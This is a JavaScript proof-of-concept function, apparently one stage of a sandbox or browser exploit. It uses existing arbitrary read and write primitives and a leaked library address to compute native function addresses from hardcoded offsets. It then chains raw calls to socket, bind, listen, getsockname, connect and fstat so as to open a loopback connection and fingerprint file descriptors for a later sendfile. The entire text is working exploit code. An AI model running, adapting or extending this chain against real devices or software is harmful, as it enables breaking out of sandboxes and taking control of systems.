// TCP with getsockname + fd fingerprinting.
// bind 127.0.0.1:0 -> listen -> getsockname into a shared sockaddr -> connect.
// fstat 5..9 into 0x100 buffers to find a regular file for sendfile.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;

  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2);
  write8(saBind + 2, 0); write8(saBind + 3, 0);      // port 0 = kernel picks
  write32(saBind + 4, 0x0100007f);                   // 127.0.0.1

  const saOut = malloc(16);
  for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);

  const st = [];
  for (let i = 0; i < 5; i++) {
    const p = malloc(0x100);
    for (let j = 0; j < 0x100; j++) write8(p + j, 0);
    st.push(p);
  }

  const socket     = S(0x1bb10); // 97
  const bind       = S(0x1d210); // 104
  const listen     = S(0x1b710); // 106
  const getsockname = S(0x1d3f0); // 32
  const connect    = S(0x1cbe0); // 98
  const fstat      = S(0x1d760); // 189

  globalThis.PROBE_OUTPUTS = [
    { tag: 'st5', addr: st[0], length: 64 },
    { tag: 'st6', addr: st[1], length: 64 },
    { tag: 'st7', addr: st[2], length: 64 },
    { tag: 'st8', addr: st[3], length: 64 },
    { tag: 'st9', addr: st[4], length: 64 },
    { tag: 'saOut', addr: saOut, length: 16 },
  ];

  return [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind0' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'getsockname' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    { address: fstat, args: [5, st[0]], tag: 'fstat5' },
    { address: fstat, args: [6, st[1]], tag: 'fstat6' },
    { address: fstat, args: [7, st[2]], tag: 'fstat7' },
    { address: fstat, args: [8, st[3]], tag: 'fstat8' },
    { address: fstat, args: [9, st[4]], tag: 'fstat9' },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
  ];
}
